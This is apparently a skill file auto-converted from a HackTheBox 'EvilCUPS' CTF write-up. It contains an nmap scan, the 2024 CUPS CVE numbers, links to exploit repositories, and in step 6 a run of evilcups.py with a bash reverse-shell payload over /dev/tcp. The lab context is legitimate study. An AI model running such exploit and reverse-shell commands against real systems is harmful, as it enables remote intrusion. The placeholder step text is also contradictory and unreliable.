---
id: challenge-nmap-01d52c
name: Nmap
description: EvilCUPS is all about the recent CUPS exploits that have made a lot of news in September 2024.
category: misc
triggers: [nmap, networking, ctf 11]
tools: [nmap, netcat, python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-2b472b2c42df
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-2b472b2c42df.json` (`TECH-E5371836B8FCFF78`)
**Source validation:** `imported`

## When to use

- Nmap
- networking
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/EvilCUPS] └─$ nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-25 15:09 UTC Nmap scan report for {target_ip} Host is up (0.53s latency). Not shown: 998 closed tcp ports (reset) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0) | ssh-hostkey: | 256 36:49:95:03:8d:b4:4c:6e:a9:25:92:af:3c:9e:06:66 (ECDSA) |_ 256 9f:a4:a9:39:11:20:e0:96:ee:c4:9a:69:28:95:0c:60 (ED25519) 63

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** CUPS stands for Common Unix Printing System. It is a modular, open-source printing system developed by Apple Inc. that allows Unix-like operating systems (including Linux and macOS) to handle printing tasks.

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: CVE-2024-47176 CVE-2024-47076 CVE-2024-47175 CVE-2024-47177

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** https://www.evilsocket.net/2024/09/26/Attacking-UNIX-systems-via-CUPS-Part-I/#Remote-Command-Execution-chain

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** https://github.com/IppSec/evil-cups https://github.com/Alie-N/cups-vulnerability-exploit

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/EvilCUPS/evil-cups] └─$ python3 evilcups.py -h evilcups.py ┌──(wither㉿localhost)-[~/Templates/htb-labs/EvilCUPS/evil-cups] └─$ python3 evilcups.py {target_ip} {target_ip} 'bash -c "bash -i >& /dev/tcp/{target_ip}/443 0>&1"' IPP Server Listening on ('{target_ip}', 12345) Sending udp packet to {target_ip}:631... Please wait this normally takes 30 seconds... 28 elapsed target connected, sending payload ... target connected, sending payload ...

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
